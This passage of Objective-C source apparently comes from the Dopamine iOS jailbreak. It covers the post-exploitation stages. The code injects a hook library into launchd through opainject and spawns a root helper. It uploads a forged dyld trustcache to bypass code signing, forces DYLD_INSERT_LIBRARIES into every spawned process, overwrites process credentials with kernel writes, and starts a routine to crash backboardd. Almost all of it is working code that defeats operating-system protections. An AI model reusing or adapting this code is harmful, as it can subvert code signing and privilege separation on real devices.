    // 4. Configure the helper and spawn it as uid 0 through launchd.
    char *manifestHash = boot_manifest_hash();
    NSString *hashString = (manifestHash && manifestHash[0]) ? [NSString stringWithUTF8String:manifestHash] : @"";
    static const char rootCharset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    char rootSuffix[7] = {0};
    for (int i = 0; i < 6; i++) {
        rootSuffix[i] = rootCharset[arc4random_uniform((uint32_t)(sizeof(rootCharset) - 1))];
    }
    NSString *rootName = [NSString stringWithFormat:@"dopamine-%s", rootSuffix];
    NSString *reportPath = [docs stringByAppendingPathComponent:@"krw-probe.txt"];
    NSString *config = [NSString stringWithFormat:
        @"DOCS=%@\nROOTNAME=%@\nHASH=%@\nBASEBIN_TAR=%@\nBOOTSTRAP_TAR=%@\nREPORT_PATH=%@\n",
        docs, rootName, hashString ?: @"", bundleBasebinTar, bootstrapTarPath, reportPath];
    [fileManager removeItemAtPath:resultPath error:nil];
    [fileManager removeItemAtPath:logPath error:nil];
    NSError *writeError = nil;
    if (![config writeToFile:configPath atomically:YES encoding:NSUTF8StringEncoding error:&writeError]) {
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: writing the helper config failed: %@", writeError.localizedDescription ?: @"unknown"]];
    }

    int spawnPid = -1;
    NSString *remoteDetail = @"";
    BOOL spawnOK = TerminusRCSpawnRootHelper(helperPath, @"setup", configPath, &spawnPid, &remoteDetail);
    TerminusProgress([NSString stringWithFormat:@"APP rootenv spawn ok=%d pid=%d detail=%@", spawnOK, spawnPid, remoteDetail ?: @""]);
    if (!spawnOK) {
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: launchd could not spawn the root helper (%@)", remoteDetail ?: @"unknown"]];
    }

    // 5. Wait for the helper result file (bootstrap extraction takes a while).
    NSString *resultText = nil;
    NSTimeInterval deadline = NSProcessInfo.processInfo.systemUptime + 300.0;
    while (NSProcessInfo.processInfo.systemUptime < deadline) {
        resultText = [NSString stringWithContentsOfFile:resultPath encoding:NSUTF8StringEncoding error:nil];
        if (resultText.length) break;
        usleep(200 * 1000);
    }
    if (!resultText.length) {
        NSString *tail = [self terminusFileTail:logPath maxLength:1200];
        TerminusProgress([NSString stringWithFormat:@"APP rootenv helper timeout log=%@", tail]);
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: the root helper did not finish. Helper log: %@", tail.length ? tail : @"(empty)"]];
    }

    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    for (NSString *line in [resultText componentsSeparatedByString:@"\n"]) {
        NSRange equals = [line rangeOfString:@"="];
        if (equals.location == NSNotFound || equals.location == 0) continue;
        result[[line substringToIndex:equals.location]] = [line substringFromIndex:equals.location + 1];
    }
    int helperStatus = [result[@"STATUS"] intValue];
    NSString *rootPath = result[@"ROOT"];
    NSString *helperLog = [self terminusFileTail:logPath maxLength:1200];
    TerminusProgress([NSString stringWithFormat:@"APP rootenv helper status=%d root=%@ log=%@", helperStatus, rootPath ?: @"", helperLog]);
    if (helperStatus != 0 || !rootPath.length) {
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: the root helper failed (status=%d). Helper log: %@", helperStatus, helperLog.length ? helperLog : @"(empty)"]];
    }
    if (![fileManager fileExistsAtPath:rootPath]) {
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: helper reported a missing root at %@", rootPath]];
    }
    if (gSystemInfo.jailbreakInfo.rootPath) free(gSystemInfo.jailbreakInfo.rootPath);
    gSystemInfo.jailbreakInfo.rootPath = strdup(rootPath.UTF8String);
    NSString *line = [NSString stringWithFormat:@"Terminus: root helper prepared %@ (launchd spawn pid=%d)", rootPath, spawnPid];
    NSLog(@"[Terminus] %@", line);
    [[DOUIManager sharedInstance] sendLog:line debug:NO];
    return nil;
}

// Terminus direct mode: there is no boomerang port to hand the primitives over.
// The app writes the serialized system info into Documents, the root helper
// copies it into the jailbreak root and runs opainject on launchd, and
// launchdhook loads the system info from that file before it initializes
// Terminus inside launchd.
- (NSError *)injectLaunchdHookTerminusDirect
{
    TerminusProgress(@"APP launchd hook bridge begin");
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSString *sysinfoPath = [docs stringByAppendingPathComponent:@"terminus-sysinfo.txt"];
    if (jbinfo_serialize_to_file(sysinfoPath.fileSystemRepresentation) != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : @"Terminus: could not serialize the system info for launchdhook"}];
    }
    NSUInteger sysinfoSize = [NSData dataWithContentsOfFile:sysinfoPath].length;
    TerminusProgress([NSString stringWithFormat:@"APP sysinfo serialized bytes=%lu", (unsigned long)sysinfoSize]);
    if (sysinfoSize == 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : @"Terminus: the serialized system info file is empty"}];
    }

    // Hand the single kernel bulk session to launchd before its hook loads;
    // launchd opens its own session during Terminus initialization.
    [self releaseAppBulkSessionAndResumeLaunchd];

    NSDictionary *injectResult = nil;
    int injectStatus = DOTerminusAgentCommand(@[@"inject"], &injectResult);
    if (injectStatus != 0 || [injectResult[@"STATUS"] intValue] != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Terminus: opainject into launchd failed (status=%d, %@)", injectStatus, injectResult[@"DETAIL"] ?: @"no detail"]}];
    }

    // launchdhook initializes Terminus and installs its hooks before the
    // jbserver answers, so poll until it is ready.
    BOOL serverReady = NO;
    for (int attempt = 0; attempt < 1200 && !serverReady; attempt++) {
        serverReady = jbclient_dopamine_is_jailbroken(NULL);
        if (!serverReady) usleep(50 * 1000);
    }
    TerminusProgress([NSString stringWithFormat:@"APP launchd hook ready=%d", serverReady]);
    if (!serverReady) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : @"Terminus: launchd was injected but its jailbreak server did not become ready"}];
    }
    return nil;
}

- (NSError *)injectLaunchdHook
{
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        return [self injectLaunchdHookTerminusDirect];
    }
    NSError *templateError = [self installTerminusTemplatesForLaunchd];
    if (templateError) return templateError;

    // Host a boomerang server that will be used by launchdhook to get the jailbreak primitives from this app
    mach_port_t serverPort = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &serverPort);
    mach_port_insert_right(mach_task_self(), serverPort, serverPort, MACH_MSG_TYPE_MAKE_SEND);
    
    struct boomerang_info info;
    info.serverPort = serverPort;
    info.boomerangDone = dispatch_semaphore_create(0);
    
    pthread_t boomerangThread;
    pthread_create(&boomerangThread, NULL, (void *(*)(void *))boomerang_server, &info);
    pthread_detach(boomerangThread);

    // Stash port to server in launchd's initPorts[2]
    // Since we don't have the neccessary entitlements, we need to do it over jbctl
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    posix_spawnattr_set_registered_ports_np(&attr, (mach_port_t[]){MACH_PORT_NULL, MACH_PORT_NULL, serverPort}, 3);
    pid_t spawnedPid = 0;
    const char *jbctlPath = JBROOT_PATH("/basebin/jbctl");
    int spawnError = posix_spawn(&spawnedPid, jbctlPath, NULL, &attr, (char *const *)(const char *[]){ jbctlPath, "internal", "launchd_stash_port", NULL }, NULL);
    if (spawnError != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Spawning jbctl failed with error code %d", spawnError]}];
    }
    posix_spawnattr_destroy(&attr);
    int status = 0;
    do {
        if (waitpid(spawnedPid, &status, 0) == -1) {
            return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : @"Waiting for jbctl failed"}];
        }
    } while (!WIFEXITED(status) && !WIFSIGNALED(status));

    // Hand the single kernel bulk session to launchd before its hook loads;
    // launchd opens its own session during Terminus initialization.
    [self releaseAppBulkSessionAndResumeLaunchd];

    // Inject launchdhook.dylib into launchd via opainject
    int r = exec_cmd(JBROOT_PATH("/basebin/opainject"), "1", JBROOT_PATH("/basebin/launchdhook.dylib"), NULL);
    if (r != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"opainject failed with error code %d", r]}];
    }

    // Wait for everything to finish
    dispatch_semaphore_wait(info.boomerangDone, DISPATCH_TIME_FOREVER);
    mach_port_deallocate(mach_task_self(), serverPort);

    // launchd sends the done message before it finishes installing its hooks,
    // so wait until its jbserver answers before the app starts using it.
    BOOL serverReady = NO;
    for (int attempt = 0; attempt < 600 && !serverReady; attempt++) {
        serverReady = jbclient_dopamine_is_jailbroken(NULL);
        if (!serverReady) usleep(50 * 1000);
    }
    if (!serverReady) {
        NSLog(@"[Terminus] launchd jbserver did not become ready after injection");
    }

    return nil;
}

- (NSError *)applyProtection
{
    int r = [[DOEnvironmentManager sharedManager] setPrivatePrebootProtected:YES];
    if (r != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitProtection userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Failed initializing protection with error: %d", r]}];
    }
    return nil;
}

// Terminus direct mode: basebin_generate and the cdhash collection need root
// and kernel reads, so the root helper does both and returns the cdhash of the
// merged dyld. The app then uploads the dyld trustcache and mounts fakelib.
- (NSError *)createFakeLibTerminusDirect
{
    TerminusProgress(@"APP fakelib begin");
    NSDictionary *result = nil;
    int status = DOTerminusAgentCommand(@[@"fakelib"], &result);
    if (status != 0 || [result[@"STATUS"] intValue] != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Terminus: generating fakelib failed (status=%d, %@)", status, result[@"DETAIL"] ?: @"no detail"]}];
    }
    NSString *cdhashHex = result[@"CDHASH"];
    if (cdhashHex.length != CS_CDHASH_LEN * 2) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Terminus: helper returned an invalid dyld cdhash (%@)", cdhashHex ?: @"none"]}];
    }
    cdhash_t cdhashes[1];
    memset(cdhashes[0], 0, CS_CDHASH_LEN);
    for (size_t i = 0; i < CS_CDHASH_LEN; i++) {
        NSString *byteString = [cdhashHex substringWithRange:NSMakeRange(i * 2, 2)];
        unsigned int byte = 0;
        [[NSScanner scannerWithString:byteString] scanHexInt:&byte];
        cdhashes[0][i] = (uint8_t)byte;
    }
    TerminusProgress([NSString stringWithFormat:@"APP fakelib dyld cdhash=%@", cdhashHex]);

    trustcache_file_v1 *dyldTCFile = NULL;
    int r = trustcache_file_build_from_cdhashes(cdhashes, 1, &dyldTCFile);
    if (r != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : @"Failed to build dyld trustcache"}];
    }
    int sessionStatus = [self acquireAppBulkSession];
    if (sessionStatus != 0) {
        free(dyldTCFile);
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Terminus fast session unavailable for dyld trustcache (%d)", sessionStatus]}];
    }
    int uploadResult = 1;
    @try {
        uploadResult = trustcache_file_upload_with_uuid(dyldTCFile, DYLD_TRUSTCACHE_UUID);
    } @finally {
        [self releaseAppBulkSessionAndResumeLaunchd];
    }
    free(dyldTCFile);
    if (uploadResult != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Failed to upload dyld trustcache: %d", uploadResult]}];
    }

    r = [[DOEnvironmentManager sharedManager] setFakelibMounted:YES];
    if (r != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Mounting fakelib failed with error: %d", r]}];
    }

    // Now that fakelib is up, we want to make systemhook inject into any binary we spawn
    setenv("DYLD_INSERT_LIBRARIES", "/usr/lib/systemhook.dylib", 1);
    TerminusProgress(@"APP fakelib ready");
    return nil;
}

- (NSError *)createFakeLib
{
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        return [self createFakeLibTerminusDirect];
    }
    int r = basebin_generate(false);
    if (r != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Creating fakelib failed with error: %d", r]}];
    }

    cdhash_t *cdhashes = NULL;
    uint32_t cdhashesCount = 0;
    file_collect_untrusted_cdhashes_by_path(JBROOT_PATH("/basebin/.fakelib/dyld"), &cdhashes, &cdhashesCount);
    if (cdhashesCount != 1) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Got unexpected number of cdhashes for dyld???: %d", cdhashesCount]}];
    
    trustcache_file_v1 *dyldTCFile = NULL;
    r = trustcache_file_build_from_cdhashes(cdhashes, cdhashesCount, &dyldTCFile);
    free(cdhashes);
    if (r == 0) {
        int sessionStatus = [self acquireAppBulkSession];
        if (sessionStatus != 0) {
            free(dyldTCFile);
            return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Terminus fast session unavailable for dyld trustcache (%d)", sessionStatus]}];
        }
        int uploadResult = 1;
        @try {
            uploadResult = trustcache_file_upload_with_uuid(dyldTCFile, DYLD_TRUSTCACHE_UUID);
        } @finally {
            [self releaseAppBulkSessionAndResumeLaunchd];
        }
        if (uploadResult != 0) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Failed to upload dyld trustcache: %d", uploadResult]}];
        free(dyldTCFile);
    }
    else {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : @"Failed to build dyld trustcache"}];
    }
    
    r = [[DOEnvironmentManager sharedManager] setFakelibMounted:YES];
    if (r != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedInitFakeLib userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Mounting fakelib failed with error: %d", r]}];
    }
    
    // Now that fakelib is up, we want to make systemhook inject into any binary we spawn
    setenv("DYLD_INSERT_LIBRARIES", "/usr/lib/systemhook.dylib", 1);
    return nil;
}

- (NSError *)ensureNoDuplicateApps
{
    NSMutableSet *dopamineInstalledAppIds = [NSMutableSet new];
    NSMutableSet *userInstalledAppIds = [NSMutableSet new];
    
    NSString *dopamineAppsPath = JBROOT_PATH(@"/Applications");
    NSString *userAppsPath = @"/var/containers/Bundle/Application";
    
    for (NSString *dopamineAppName in [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dopamineAppsPath error:nil]) {
        NSString *infoPlistPath = [[dopamineAppsPath stringByAppendingPathComponent:dopamineAppName] stringByAppendingPathComponent:@"Info.plist"];
        NSDictionary *infoDictionary = [NSDictionary dictionaryWithContentsOfFile:infoPlistPath];
        NSString *appId = infoDictionary[@"CFBundleIdentifier"];
        if (appId) {
            if (![dopamineInstalledAppIds containsObject:appId]) {
                [dopamineInstalledAppIds addObject:appId];
            }
            else {
                return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedDuplicateApps userInfo:@{ NSLocalizedDescriptionKey : [NSString stringWithFormat:DOLocalizedString(@"Duplicate_Apps_Error_Dopamine_App"), appId, dopamineAppsPath]}];
            }
        }
    }
    
    for (NSString *appUUID in [[NSFileManager defaultManager] contentsOfDirectoryAtPath:userAppsPath error:nil]) {
        NSString *UUIDPath = [userAppsPath stringByAppendingPathComponent:appUUID];
        for (NSString *appCandidate in [[NSFileManager defaultManager] contentsOfDirectoryAtPath:UUIDPath error:nil]) {
            if ([appCandidate.pathExtension isEqualToString:@"app"]) {
                NSString *appPath = [UUIDPath stringByAppendingPathComponent:appCandidate];
                NSString *infoPlistPath = [appPath stringByAppendingPathComponent:@"Info.plist"];
                NSDictionary *infoDictionary = [NSDictionary dictionaryWithContentsOfFile:infoPlistPath];
                NSString *appId = infoDictionary[@"CFBundleIdentifier"];
                if (appId) {
                    [userInstalledAppIds addObject:appId];
                }
            }
        }
    }
    
    NSMutableSet *duplicateApps = dopamineInstalledAppIds.mutableCopy;
    [duplicateApps intersectSet:userInstalledAppIds];
    if (duplicateApps.count) {
        NSMutableString *duplicateAppsString = [NSMutableString new];
        [duplicateAppsString appendString:@"["];
        BOOL isFirst = YES;
        for (NSString *duplicateApp in duplicateApps) {
            if (isFirst) isFirst = NO;
            else [duplicateAppsString appendString:@", "];
            [duplicateAppsString appendString:duplicateApp];
        }
        [duplicateAppsString appendString:@"]"];
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedDuplicateApps userInfo:@{ NSLocalizedDescriptionKey : [NSString stringWithFormat:DOLocalizedString(@"Duplicate_Apps_Error_User_App"), duplicateAppsString, dopamineAppsPath]}];
    }
    
    for (NSString *dopamineAppId in dopamineInstalledAppIds) {
        LSApplicationProxy *appProxy = [LSApplicationProxy applicationProxyForIdentifier:dopamineAppId];
        if (appProxy.installed) {
            NSString *appProxyPath = [[appProxy.bundleURL.path stringByResolvingSymlinksInPath] stringByStandardizingPath];
            if (![appProxyPath hasPrefix:dopamineAppsPath]) {
                return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedDuplicateApps userInfo:@{ NSLocalizedDescriptionKey : [NSString stringWithFormat:DOLocalizedString(@"Duplicate_Apps_Error_Icon_Cache"), dopamineAppId, dopamineAppsPath, appProxy.bundleURL.path]}];
            }
        }
    }
    
    return nil;
}

- (NSError *)removeJailbreak
{
    if (@available(iOS 18.0, *)) {
        // On iOS 18+, jailbreak apps persist on the home screen even after a reboot into unjailbroken state
        // So we need to remove them from icon cache before deleting the bootstrap
        [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Rebuilding Icon Cache") debug:NO];
        [[DOEnvironmentManager sharedManager] rebuildIconCache];
    }

    NSError *err;
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Removing Jailbreak") debug:NO];
    err = [[DOEnvironmentManager sharedManager] deleteBootstrap];
    if (err) return err;

    return nil;
}

- (NSError *)finalizeBootstrapIfNeeded
{
    return [[DOEnvironmentManager sharedManager] finalizeBootstrap];
}

- (NSError *)cleanUpPostExploitation
{
    if (@available(iOS 17.0, *)) {
        if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
            // The app credential was never changed. ucred is in an SPRR
            // read-only zone on this kernel, so these stores would panic.
            TerminusProgress(@"APP post-exploit restore skipped (writable-only)");
            return nil;
        }
        [self acquireAppBulkSession];
        @try {
            TerminusProgress(@"APP post-exploit restore begin");
            uint64_t proc = proc_self();
            uint64_t ucred = proc_ucred(proc);

            // Get uid 0
            kwrite32(ucred + koffsetof(ucred, svuid), 501);
            kwrite32(ucred + koffsetof(ucred, ruid), 501);
            kwrite32(ucred + koffsetof(ucred, uid), 501);

            // Get gid 0
            kwrite32(ucred + koffsetof(ucred, rgid), 501);
            kwrite32(ucred + koffsetof(ucred, svgid), 501);
            kwrite32(ucred + koffsetof(ucred, groups), 501);
            TerminusProgress(@"APP post-exploit restore done");
        } @finally {
            [self releaseAppBulkSessionAndResumeLaunchd];
        }
    }

    return nil;
}

- (void)runWithError:(NSError **)errOut didRemoveJailbreak:(BOOL*)didRemove showLogs:(BOOL *)showLogs
{
    @try {
        [self runWithErrorInternal:errOut didRemoveJailbreak:didRemove showLogs:showLogs];
    } @finally {
        [self releaseAppBulkSessionAndResumeLaunchd];
    }
}

- (void)runWithErrorInternal:(NSError **)errOut didRemoveJailbreak:(BOOL*)didRemove showLogs:(BOOL *)showLogs
{
    BOOL removeJailbreakEnabled = [[DOPreferenceManager sharedManager] boolPreferenceValueForKey:@"removeJailbreakEnabled" fallback:NO];
    BOOL tweaksEnabled = [[DOPreferenceManager sharedManager] boolPreferenceValueForKey:@"tweakInjectionEnabled" fallback:YES];
    BOOL idownloadEnabled = [[DOPreferenceManager sharedManager] boolPreferenceValueForKey:@"idownloadEnabled" fallback:NO];
    BOOL appJITEnabled = [[DOPreferenceManager sharedManager] boolPreferenceValueForKey:@"appJITEnabled" fallback:YES];
    NSNumber *jetsamMultiplierOption = [[DOPreferenceManager sharedManager] preferenceValueForKey:@"jetsamMultiplier"];
    
    struct utsname systemInfo;
    uname(&systemInfo);
    NSString *startLog = [NSString stringWithFormat:@"Starting Jailbreak (Model: %s, %@, Configuration: {removeJailbreak=%d, tweakInjection=%d, idownload=%d, appJIT=%d})", systemInfo.machine, NSProcessInfo.processInfo.operatingSystemVersionString, removeJailbreakEnabled, tweaksEnabled, idownloadEnabled, appJITEnabled];
    [[DOUIManager sharedInstance] sendLog:startLog debug:YES];
    
    *errOut = [self gatherSystemInformation];
    if (*errOut) return;
    *errOut = [self doExploitation];
    if (*errOut) {
        // We don't care about the return value of cleanup at this point, we just need to prevent a panic on exit
        [self cleanUpExploits];
        return;
    }
    
    gSystemInfo.jailbreakSettings.markAppsAsDebugged = appJITEnabled;
    gSystemInfo.jailbreakSettings.jetsamMultiplier = jetsamMultiplierOption ? (jetsamMultiplierOption.doubleValue / 2) : 0;
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Building Phys R/W Primitive") debug:NO];
    *errOut = [self buildPhysRWPrimitive];
    if (*errOut) {
        [self cleanUpExploits];
        return;
    }
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Cleaning Up Exploits") debug:NO];
    *errOut = [self cleanUpExploits];
    if (*errOut) return;
    
    // We will not be able to reset this after elevating privileges, so do it now
    if (removeJailbreakEnabled) [[DOPreferenceManager sharedManager] setPreferenceValue:@NO forKey:@"removeJailbreakEnabled"];

    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Elevating Privileges") debug:NO];
    *errOut = [self elevatePrivileges];

    if (*errOut) return;
    *errOut = [self showNonDefaultSystemApps];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        [[DOUIManager sharedInstance] sendLog:@"Terminus: system apps shown" debug:NO];
    }
    *errOut = [self ensureDevModeEnabled];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }

    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        // The app credential is read-only here, so a root helper spawned by
        // launchd creates the jailbreak root, installs BaseBin and extracts the
        // Procursus bootstrap.
        *errOut = [self prepareTerminusEnvironment];
        if (*errOut) {
            [self cleanUpPostExploitation];
            return;
        }
        [[DOUIManager sharedInstance] sendLog:@"Terminus: jailbreak root ready" debug:NO];
        [[DOUIManager sharedInstance] sendLog:@"Terminus: bootstrap extracted" debug:NO];
    }
    else {
        // Now that we are unsandboxed, populate the jailbreak root path
        *errOut = [[DOEnvironmentManager sharedManager] ensureJailbreakRootExists];
        if (*errOut) {
            [self cleanUpPostExploitation];
            return;
        }
        
        *errOut = [[DOEnvironmentManager sharedManager] prepareBootstrap];
        if (*errOut) return;
    }
    setenv("PATH", "/sbin:/bin:/usr/sbin:/usr/bin:/var/jb/sbin:/var/jb/bin:/var/jb/usr/sbin:/var/jb/usr/bin", 1);
    setenv("TERM", "xterm-256color", 1);

    *errOut = [[DOEnvironmentManager sharedManager] updateBootLogo];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }
    
    if (!tweaksEnabled && ![[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        printf("Creating safe mode marker file since tweaks were disabled in settings\n");
        [[NSData data] writeToFile:JBROOT_PATH(@"/basebin/.safe_mode") atomically:YES];
    }
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Loading BaseBin TrustCache") debug:NO];
    *errOut = [self loadBasebinTrustcache];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }

    if (removeJailbreakEnabled) {
        *errOut = [self removeJailbreak];
        [self cleanUpPostExploitation];
        if (!*errOut) *didRemove = YES;
        return;
    }

    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Initializing Environment") debug:NO];
    *errOut = [self injectLaunchdHook];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }
    
    // After the launchd hook is initialized, we need to make the app believe the device is jailbroken
    NSString *jailbrokenVersion = nil;
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        // The app is sandboxed and cannot read the version file itself; ask
        // the launchd jailbreak server for it.
        char *versionC = NULL;
        if (jbclient_dopamine_is_jailbroken(&versionC) && versionC) {
            jailbrokenVersion = [[NSString stringWithUTF8String:versionC] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
        }
        if (versionC) free(versionC);
    }
    else {
        jailbrokenVersion = [NSString stringWithContentsOfFile:JBROOT_PATH(@"/basebin/.version") encoding:NSUTF8StringEncoding error:nil];
    }
    [[DOEnvironmentManager sharedManager] setJailbroken:YES withVersion:jailbrokenVersion];
    
    // Now that we can, protect important system files by bind mounting on top of them
    // This will be always be done during the userspace reboot
    // We also do it now though in case there is a failure between the now step and the userspace reboot
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Initializing Protection") debug:NO];
    *errOut = [self applyProtection];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Applying Bind Mount") debug:NO];
    *errOut = [self createFakeLib];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }
    
    // Unsandbox iconservicesagent so that app icons can work
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        DOTerminusAgentCommand(@[@"exec", @"/var/jb/usr/bin/killall", @"-9", @"iconservicesagent"], NULL);
    }
    else {
        exec_cmd_trusted(JBROOT_PATH("/usr/bin/killall"), "-9", "iconservicesagent", NULL);
    }
    
    *errOut = [self finalizeBootstrapIfNeeded];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }
    
    [[DOEnvironmentManager sharedManager] setIDownloadEnabled:idownloadEnabled needsUnsandbox:NO];
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Checking For Duplicate Apps") debug:NO];
    *errOut = [self ensureNoDuplicateApps];
    if (*errOut) {
        [self cleanUpPostExploitation];
        *showLogs = NO;
        return;
    }
    *errOut = [self cleanUpPostExploitation];


    //printf("Starting launch daemons...\n");
    //exec_cmd_trusted(JBROOT_PATH("/usr/bin/uicache"), "-a", NULL);
    //exec_cmd_trusted(JBROOT_PATH("/usr/bin/launchctl"), "bootstrap", "system", JBROOT_PATH("/Library/LaunchDaemons"), NULL);
    //exec_cmd_trusted(JBROOT_PATH("/usr/bin/launchctl"), "bootstrap", "system", JBROOT_PATH("/basebin/LaunchDaemons"), NULL);
    // Note: This causes the app to freeze in some instances due to launchd only having physrw_pte, we might want to only do it when neccessary
    // It's only neccessary when we don't immediately userspace reboot
    
    printf("Done!\n");
}

- (void)finalize
{
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Rebooting Userspace") debug:NO];
    [[DOEnvironmentManager sharedManager] rebootUserspace];
}

- (IOSurfaceRef)allocatePurpleGfxMemWithSize:(size_t)size
{
    NSDictionary *surfaceProperties = @{
        @"IOSurfaceMemoryRegion" : @"PurpleGfxMem",
        @"IOSurfaceAllocSize" : @(size),
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)surfaceProperties);
}

- (BOOL)surfaceIsContiguous:(IOSurfaceRef)surface
{
    vm_address_t mem_addr = (vm_address_t)IOSurfaceGetBaseAddress(surface);
    vm_size_t mem_size = (vm_size_t)IOSurfaceGetAllocSize(surface);
    vm_region_submap_short_info_data_64_t info = {0};
    uint32_t count = VM_REGION_SUBMAP_SHORT_INFO_COUNT_64;
    natural_t depth = 9999999;
    
    kern_return_t kr = vm_region_recurse_64(mach_task_self(), &mem_addr, &mem_size, &depth, (vm_region_recurse_info_t)&info, &count);
    return (kr == 0 && info.share_mode == SM_EMPTY && info.object_id != 0);
}

- (BOOL)contiguousMappingWorks
{
    IOSurfaceRef surface = [self allocatePurpleGfxMemWithSize:0x8000];
    if (surface == NULL) return false;
    
    BOOL contiguous = [self surfaceIsContiguous:surface];
    CFRelease(surface);
    return contiguous;
}

- (BOOL)contiguousMappingWorkaroundNeeded
{
    DOExploit *kernelExploit = [DOExploitManager sharedManager].selectedKernelExploit;
    if ([kernelExploit hasRequirement:@"contiguousMapping"]) {
        return ![self contiguousMappingWorks];
    }
    return NO;
}

- (int)crashBackboardd
{
#pragma pack(push, 4)
    typedef struct {
        mach_msg_header_t header;
        mach_msg_body_t body;
        mach_msg_ool_descriptor_t archive;
        NDR_record_t ndr;
        mach_msg_type_number_t archiveLength;
    } Request;
#pragma pack(pop)
    
    kern_return_t bootstrap_look_up(mach_port_t, const char *, mach_port_t *);
    
    NSData *archive =
        [NSKeyedArchiver archivedDataWithRootObject:@[ @[] ]
                              requiringSecureCoding:YES
                                              error:nil];
